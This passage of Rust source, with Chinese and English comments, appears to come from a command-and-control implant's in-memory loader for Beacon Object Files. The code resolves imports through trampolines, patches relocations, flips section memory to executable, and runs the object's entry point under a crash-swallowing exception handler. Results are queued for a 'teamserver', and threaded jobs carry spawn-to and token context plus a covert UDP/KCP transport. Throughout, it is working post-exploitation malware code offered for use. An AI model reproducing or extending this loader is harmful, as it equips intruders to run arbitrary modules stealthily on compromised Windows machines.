                    match put_slot(near_arena, near_arena_len, &mut near_cursor, addr) {
                        Some(slot_addr) => {
                            resolved_imports.insert(sym_idx_key, slot_addr);
                        }
                        None => missing_symbols.push(sym_name.clone()),
                    }
                } else {
                    missing_symbols.push(sym_name.clone());
                }
            }
        } else if let Some(addr) = resolve_direct_runtime_symbol(sym_name) {
            // 直接调用形态（`call rel32`）：不能把 ntdll 的高地址写进位移，
            // 改指向紧贴 BOF 的跳板；跳板只是 `jmp [rip]`，调用语义不变。
            match near_alloc(near_arena, near_arena_len, &mut near_cursor, THUNK_SIZE) {
                Some(thunk) => {
                    write_thunk(thunk, addr);
                    resolved_imports.insert(sym_idx_key, thunk);
                }
                None => missing_symbols.push(sym_name.clone()),
            }
        } else {
            // 未知的裸外部符号：记进缺失清单，由下面的统一失败路径处理。
            missing_symbols.push(sym_name.clone());
        }
    }

    // Report missing symbols
    if !missing_symbols.is_empty() {
        let mut callbacks = Vec::new();
        for sym in &missing_symbols {
            let mut payload = Vec::new();
            let sym_bytes = sym.as_bytes();
            payload.extend_from_slice(&(sym_bytes.len() as u32).to_le_bytes());
            tracing::info!(
                resolved = resolved_imports.len(),
                missing = missing_symbols.len(),
                "BOF: import resolution complete"
            );
            payload.extend_from_slice(sym_bytes);
            callbacks.push(BofCallback {
                callback_type: BOF_SYMBOL_NOT_FOUND,
                payload,
                request_id: 0,
            });
        }
        callbacks.push(BofCallback {
            callback_type: BOF_COULD_NOT_RUN,
            payload: Vec::new(),
            request_id: 0,
        });

        // bof_memory 在 return 时 Drop：段映射自动解除 / 回退私页自动释放。

        return BofResult { callbacks };
    }
    let imports_done = started.elapsed();

    // ── Apply relocations ───────────────────────────────────────────────

    tracing::info!("BOF: applying relocations");
    for reloc in &plan.relocations {
        let Some(&base) = section_bases.get(reloc.section_idx) else {
            continue;
        };
        if base.is_null() {
            continue;
        }

        let sym_index = reloc.symbol_index;
        let target_addr = if let Some(&imp_addr) = resolved_imports.get(&sym_index) {
            imp_addr
        } else if external_symbols.contains_key(&sym_index) {
            // 外部符号没解析出地址时不能把 0 补进 patch site：`call rel32`
            // 会跳到「rip 高位 + 0」的垃圾页，比直接失败危险得多；跳过，
            // 让 BOF 走 missing symbol 失败路径。
            warn!(
                symbol_index = sym_index,
                "BOF: relocation references unresolved external symbol, skipped"
            );
            continue;
        } else if let Some(symbol) = plan.symbols.get(sym_index) {
            match symbol.section_idx {
                Some(sec_idx)
                    if sec_idx < section_bases.len() && !section_bases[sec_idx].is_null() =>
                {
                    section_bases[sec_idx] as u64 + u64::from(symbol.value)
                }
                // 与原始 symbol_values 语义一致：无节/越界/空节符号地址为 0。
                _ => 0,
            }
        } else {
            continue;
        };

        let patch_addr = unsafe { base.add(reloc.virtual_address as usize) };

        match reloc.reloc_type {
            IMAGE_REL_AMD64_REL32 => {
                // RIP-relative 32-bit displacement.
                //
                // IMPORTANT: the existing 4-byte value at the patch site is
                // an addend left by the compiler — typically the offset of a
                // variable within its section (e.g. `.data+0x10` to reach
                // the `output` global).  When the relocation references a
                // section symbol (value=0), this addend is the ONLY thing
                // identifying the specific variable.  We must ADD it to our
                // computed delta, not overwrite it.  For import/external
                // symbols the addend is 0, so this is always safe.
                let rip = patch_addr as u64 + 4; // next instruction
                let addend = unsafe { ptr_read_i32(patch_addr) } as u64;
                let delta = target_addr.wrapping_add(addend).wrapping_sub(rip) as i32;
                unsafe {
                    std::ptr::copy_nonoverlapping(delta.to_le_bytes().as_ptr(), patch_addr, 4);
                }
            }
            IMAGE_REL_AMD64_ADDR64 => unsafe {
                std::ptr::copy_nonoverlapping(target_addr.to_le_bytes().as_ptr(), patch_addr, 8);
            },
            IMAGE_REL_AMD64_ADDR32NB => {
                // image-relative：写的是相对 __ImageBase 的 32 位 RVA，不是绝对 VA。
                // 直接截断绝对地址会得到一个完全不沾边的位移，.pdata 一用就崩。
                let delta = target_addr.wrapping_sub(image_base) as i32;
                unsafe {
                    std::ptr::copy_nonoverlapping(delta.to_le_bytes().as_ptr(), patch_addr, 4);
                }
            }
            _ => {
                // Also handle REL32_1 through REL32_5 (reloc types 5-9)
                if reloc.reloc_type >= 5 && reloc.reloc_type <= 9 {
                    let extra = (reloc.reloc_type - 4) as u64;
                    let rip = patch_addr as u64 + 4 + extra;
                    let addend = unsafe { ptr_read_i32(patch_addr) } as u64;
                    let delta = target_addr.wrapping_add(addend).wrapping_sub(rip) as i32;
                    unsafe {
                        std::ptr::copy_nonoverlapping(delta.to_le_bytes().as_ptr(), patch_addr, 4);
                    }
                }
            }
        }
    }

    // ── Set executable memory protections ───────────────────────────────

    for (i, sec) in plan.sections.iter().enumerate() {
        if section_bases[i].is_null() {
            continue;
        }
        let size = sec.aligned_size;
        if size == 0 {
            continue;
        }

        let is_exec = sec.characteristics & (IMAGE_SCN_CNT_CODE | IMAGE_SCN_MEM_EXECUTE) != 0;
        let is_write = sec.characteristics & IMAGE_SCN_MEM_WRITE != 0;

        let prot = match (is_exec, is_write) {
            // 任何情况下都不产生 RWX：可写节也只在装配期可写，执行前统一降为 RX。
            (true, true) => windows_sys::Win32::System::Memory::PAGE_EXECUTE_READ,
            (true, false) => windows_sys::Win32::System::Memory::PAGE_EXECUTE_READ,
            (false, true) => windows_sys::Win32::System::Memory::PAGE_READWRITE,
            (false, false) => windows_sys::Win32::System::Memory::PAGE_READONLY,
        };

        let _ = crate::nativecall::virtual_protect(section_bases[i].cast(), size, prot);
    }
    // 跳板/指针槽 arena 收尾：与节映像同属一块映射视图，执行前统一降成 RX。
    if near_arena_len > 0 {
        let _ = crate::nativecall::virtual_protect(
            near_arena.cast(),
            near_arena_len,
            windows_sys::Win32::System::Memory::PAGE_EXECUTE_READ,
        );
    }

    // ── Register COFF .pdata unwind table (WS-F5) ───────────────────────
    // Windows 异常/栈展开依赖 RUNTIME_FUNCTION 表。BOF 的 .pdata 已由
    // ADDR32NB 重定位为相对 __ImageBase 的 RVA；注册到系统 unwind 目录后，
    // 栈回溯可穿过 BOF 而不是停在无 unwind 信息的私有代码页。
    let mut unwind_table: Vec<
        windows_sys::Win32::System::Diagnostics::Debug::IMAGE_RUNTIME_FUNCTION_ENTRY,
    > = Vec::new();
    for (i, sec) in plan.sections.iter().enumerate() {
        if section_bases[i].is_null() || sec.size_of_raw_data == 0 {
            continue;
        }
        if sec.name_len != 5 || &sec.name_chars[..5] != b".pdata" {
            continue;
        }
        let count = (sec.size_of_raw_data as usize) / 12;
        let base = section_bases[i];
        for entry_idx in 0..count {
            let entry_off = entry_idx * 12;
            // SAFETY: size_of_raw_data 已经过边界检查，12 字节 RUNTIME_FUNCTION 完整在此节内。
            let (begin, end, unwind_info_address) = unsafe {
                let p = base.add(entry_off);
                (
                    u32::from_le_bytes([*p, *p.add(1), *p.add(2), *p.add(3)]),
                    u32::from_le_bytes([*p.add(4), *p.add(5), *p.add(6), *p.add(7)]),
                    u32::from_le_bytes([*p.add(8), *p.add(9), *p.add(10), *p.add(11)]),
                )
            };
            if begin == 0 || end <= begin {
                continue;
            }
            unwind_table
                .push(windows_sys::Win32::System::Diagnostics::Debug::IMAGE_RUNTIME_FUNCTION_ENTRY {
                BeginAddress: begin,
                EndAddress: end,
                Anonymous:
                    windows_sys::Win32::System::Diagnostics::Debug::IMAGE_RUNTIME_FUNCTION_ENTRY_0 {
                        UnwindInfoAddress: unwind_info_address,
                    },
            });
        }
    }
    // SAFETY: unwind_table stays alive on this stack until RtlDeleteFunctionTable below;
    // each entry's RVAs were relocated by ADDR32NB against image_base.
    let registered = if unwind_table.is_empty() {
        false
    } else {
        unsafe {
            windows_sys::Win32::System::Diagnostics::Debug::RtlAddFunctionTable(
                unwind_table.as_ptr(),
                unwind_table.len() as u32,
                image_base,
            )
        }
    };
    if registered {
        tracing::debug!(entries = unwind_table.len(), "BOF: registered .pdata unwind table");
    }

    tracing::info!(
        entry_found = entry_point.is_some(),
        "BOF: memory protections set, ready to execute"
    );
    let reloc_done = started.elapsed();

    // ── Execute the entry point ─────────────────────────────────────────

    // Install the output buffer into TLS so Beacon API callbacks can
    // append output during execution.
    BOF_OUTPUT_TLS.with(|cell| cell.set(&mut bof_output as *mut Vec<u8>));

    let callbacks = if let Some(ep) = entry_point {
        // BOF entry: void go(char* args, int arg_len)
        type BofEntry = unsafe extern "C" fn(*const u8, u32);
        let func: BofEntry = unsafe { std::mem::transmute(ep) };
        tracing::info!(ep = format!("{:p}", ep), "BOF: calling entry point go()");

        // VEH 在进程生命周期内只注册一次（首次执行时），此后每次执行只开关
        // 活跃窗口；catch_unwind 抓不到 Windows 硬件异常（SEH），访问违例仍靠 VEH。
        crash_veh::begin();

        // catch_unwind guards against Rust panics; hardware exceptions are
        // captured by the VEH above (it returns CONTINUE_EXECUTION, so the
        // process survives even if the BOF crashes).
        let exec_result = std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| unsafe {
            func(bof_arg_data, bof_arg_len);
        }));

        // 关闭本次执行窗口：窗口外的访问违例交回系统处理。
        crash_veh::end();

        if registered {
            // SAFETY: unwind_table is still alive and was registered above.
            unsafe {
                windows_sys::Win32::System::Diagnostics::Debug::RtlDeleteFunctionTable(
                    unwind_table.as_ptr(),
                );
            }
        }

        // If the VEH recorded a hardware exception, report it with the actual
        // exception code and faulting address — far more useful than the
        // generic C++ exception code below.
        if crash_veh::occurred() {
            let code = crash_veh::EXCEPTION_CODE.load(std::sync::atomic::Ordering::SeqCst);
            let addr = crash_veh::EXCEPTION_ADDR.load(std::sync::atomic::Ordering::SeqCst);
            let op = crash_veh::EXCEPTION_OP.load(std::sync::atomic::Ordering::SeqCst);
            let fault_va = crash_veh::EXCEPTION_FAULT_VA.load(std::sync::atomic::Ordering::SeqCst);
            tracing::error!(
                code = format!("0x{:08X}", code as u32),
                addr = format!("0x{:016X}", addr),
                op = if op == 0 {
                    "read"
                } else if op == 1 {
                    "write"
                } else if op == 8 {
                    "execute"
                } else {
                    "?"
                },
                fault_va = format!("0x{:016X}", fault_va),
                "BOF: VEH captured exception during execution"
            );
            // Return a BOF_EXCEPTION callback with the real exception code.
            vec![BofCallback {
                callback_type: BOF_EXCEPTION,
                payload: {
                    let mut p = Vec::new();
                    p.extend_from_slice(&(code as u32).to_le_bytes());
                    p.extend_from_slice(&addr.to_le_bytes());
                    p.extend_from_slice(&op.to_le_bytes());
                    p.extend_from_slice(&fault_va.to_le_bytes());
                    p
                },
                request_id: 0,
            }]
        } else {
            match exec_result {
                Ok(()) => {
                    tracing::info!(output_len = bof_output.len(), "BOF: execution completed");
                    let mut cbs = Vec::new();
                    // If there's captured output, send it
                    if !bof_output.is_empty() {
                        let mut payload = Vec::new();
                        payload.extend_from_slice(&(bof_output.len() as u32).to_le_bytes());
                        payload.extend_from_slice(&bof_output);
                        cbs.push(BofCallback {
                            callback_type: BOF_CALLBACK_OUTPUT,
                            payload,
                            request_id: 0,
                        });
                    }
                    cbs.push(BofCallback {
                        callback_type: BOF_RAN_OK,
                        payload: Vec::new(),
                        request_id: 0,
                    });
                    cbs
                }
                Err(_) => {
                    vec![BofCallback {
                        callback_type: BOF_EXCEPTION,
                        payload: {
                            let mut p = Vec::new();
                            p.extend_from_slice(&0xE06D7363u32.to_le_bytes()); // C++ exception code
                            p.extend_from_slice(&(ep as u64).to_le_bytes()); // address
                            p
                        },
                        request_id: 0,
                    }]
                }
            }
        }
    } else {
        warn!(function_name, "BOF: entry point not found");
        vec![BofCallback { callback_type: BOF_COULD_NOT_RUN, payload: Vec::new(), request_id: 0 }]
    };

    // ── Cleanup ─────────────────────────────────────────────────────────

    // bof_memory 在函数返回时 Drop：段映射（连同跳板 arena）自动解除，
    // 回退路径的私有分配也会在这里释放。

    // Clear TLS pointer — the bof_output Vec is about to go out of scope.
    BOF_OUTPUT_TLS.with(|cell| cell.set(std::ptr::null_mut()));

    tracing::debug!(
        symbols_us = u64::try_from(symbols_done.as_micros()).unwrap_or(u64::MAX),
        imports_us = u64::try_from(imports_done.as_micros()).unwrap_or(u64::MAX),
        reloc_us = u64::try_from(reloc_done.as_micros()).unwrap_or(u64::MAX),
        total_us = u64::try_from(started.elapsed().as_micros()).unwrap_or(u64::MAX),
        "BOF: loader phase timings"
    );

    BofResult { callbacks }
}

// ─── Non-Windows stub ───────────────────────────────────────────────────────

/// On non-Windows targets, BOF execution is unsupported.
#[cfg(not(windows))]
pub fn coffee_execute(
    _function_name: &str,
    _object_data: &[u8],
    _arg_data: &[u8],
    _threaded: bool,
) -> BofResult {
    coffee_execute_with_profile("", &[], &[], false, 0)
}

/// 非 Windows 分支：保留相同签名供 profile 调用点编译。
#[cfg(not(windows))]
pub fn coffee_execute_with_profile(
    _function_name: &str,
    _object_data: &[u8],
    _arg_data: &[u8],
    _threaded: bool,
    _memory_alloc: u32,
) -> BofResult {
    warn!("BOF execution is only supported on Windows");
    BofResult {
        callbacks: vec![BofCallback {
            callback_type: BOF_COULD_NOT_RUN,
            payload: Vec::new(),
            request_id: 0,
        }],
    }
}

// ─── Threaded BOF execution ─────────────────────────────────────────────────

/// Parameters transferred to a BOF thread created by [`coffee_execute_threaded`].
#[cfg(windows)]
struct BofThreadArgs {
    function_name: String,
    object_data: Vec<u8>,
    arg_data: Vec<u8>,
    memory_alloc: u32,
    output_queue: BofOutputQueue,
    request_id: u32,
    /// Spawn/token context to install on the new thread before BOF execution.
    spawn_ctx: BofContext,
    /// 停止标志：与 JobStore 共享同一个 Arc，BOF 调 SlJobStopRequested 轮询。
    stop_flag: Arc<AtomicBool>,
    /// 当前会话的 KCP 传输通道（复用 2590 屏幕 UDP socket）。
    ///
    /// `None` 表示屏幕 UDP 通道未建立，BOF 里的 `SlTransportSend/Recv`
    /// 会直接返回 `-1`，而不是假装发送成功。
    transport: Option<Arc<Mutex<KcpSession>>>,
}

/// Thread entry point for threaded BOF execution.
///
/// # Safety
///
/// `param` must point to a `Box<BofThreadArgs>` that was leaked by
/// [`coffee_execute_threaded`].  Ownership is reclaimed here.
#[cfg(windows)]
#[allow(unsafe_code)]
unsafe extern "system" fn bof_thread_entry(param: *mut std::ffi::c_void) -> u32 {
    // SAFETY: param is a Box<BofThreadArgs> leaked in coffee_execute_threaded.
    let args = unsafe { Box::from_raw(param.cast::<BofThreadArgs>()) };
    // Install spawn context on this thread so Beacon API callbacks
    // (BeaconGetSpawnTo, BeaconSpawnTemporaryProcess) see the configured paths.
    set_bof_context(&args.spawn_ctx);
    set_bof_stop_flag(&args.stop_flag);
    // 分片落点借用线程参数里的队列；线程参数在本函数返回前一直存活。
    let chunk_sink = BofChunkSink { queue: &args.output_queue, request_id: args.request_id };
    set_bof_chunk_sink(&chunk_sink);
    // BOF 线程私有地持有 KCP 会话，供 SlTransportSend/Recv 使用。
    crate::bof_transport::install(args.transport.clone());
    let result = coffee_execute_with_profile(
        &args.function_name,
        &args.object_data,
        &args.arg_data,
        false,
        args.memory_alloc,
    );
    crate::bof_transport::clear();
    clear_bof_chunk_sink();
    clear_bof_stop_flag();
    clear_bof_context();

    // Stamp the originating request ID on every callback so the teamserver can
    // correlate threaded BOF results with the correct task.
    let callbacks: Vec<BofCallback> = result
        .callbacks
        .into_iter()
        .map(|mut cb| {
            cb.request_id = args.request_id;
            cb
        })
        .collect();

    // Forward BOF callbacks to the shared output queue so the main agent loop
    // can drain and send them to the teamserver on the next iteration.
    if let Ok(mut queue) = args.output_queue.lock() {
        queue.extend(callbacks);
    }

    0
}

/// Spawn a BOF in a new Windows thread and return the thread `HANDLE`.
///
/// The returned handle (as `isize`) should be registered in a
/// [`crate::job::JobStore`] so the operator can suspend, resume, or kill the
/// thread via `CommandJob`.  Ownership of the handle is transferred to the
/// caller; close it (or let `JobStore::kill` do so) when the job is done.
///
/// BOF callbacks produced by the thread are pushed into `output_queue` so the
/// main agent loop can drain and forward them to the teamserver.
///
/// Returns `None` if `CreateThread` fails; in that case the argument memory is
/// reclaimed and no thread is started.
#[cfg(windows)]
#[allow(unsafe_code)]
#[allow(clippy::too_many_arguments)]
pub fn coffee_execute_threaded(
    function_name: String,
    object_data: Vec<u8>,
    arg_data: Vec<u8>,
    output_queue: BofOutputQueue,
    request_id: u32,
    spawn_ctx: BofContext,
    stop_flag: Arc<AtomicBool>,
    transport: Option<Arc<Mutex<KcpSession>>>,
    memory_alloc: u32,
) -> Option<*mut core::ffi::c_void> {
    let args = Box::new(BofThreadArgs {
        function_name,
        object_data,
        arg_data,
        memory_alloc,
        output_queue,
        request_id,
        spawn_ctx,
        stop_flag,
        transport,
    });
    let param = Box::into_raw(args).cast::<std::ffi::c_void>();

    // SAFETY: param points to a valid Box<BofThreadArgs>; the thread
    // reclaims it via Box::from_raw in bof_thread_entry.
    let handle = unsafe {
        windows_sys::Win32::System::Threading::CreateThread(
            std::ptr::null(),
            0,
            Some(bof_thread_entry),
            param,
            0,
            std::ptr::null_mut(),
        )
    };

    if handle.is_null() {
        // CreateThread failed — reclaim to prevent a memory leak.
        // SAFETY: param still points to our Box<BofThreadArgs>, thread was not started.
        unsafe { drop(Box::from_raw(param.cast::<BofThreadArgs>())) };
        None
    } else {
        Some(handle)
    }
}

/// Non-Windows stub: threaded BOF execution is unsupported.
///
/// Always returns `None`; callers should fall back to synchronous execution.
#[cfg(not(windows))]
pub fn coffee_execute_threaded(
    _function_name: String,
    _object_data: Vec<u8>,
    _arg_data: Vec<u8>,
    _output_queue: BofOutputQueue,
    _request_id: u32,
    _spawn_ctx: BofContext,
    _stop_flag: Arc<AtomicBool>,
    _transport: Option<Arc<Mutex<KcpSession>>>,
) -> Option<*mut core::ffi::c_void> {
    warn!("Threaded BOF execution is only supported on Windows");
    None
}

#[cfg(test)]
#[path = "coffeeldr_tests.rs"]
mod tests;
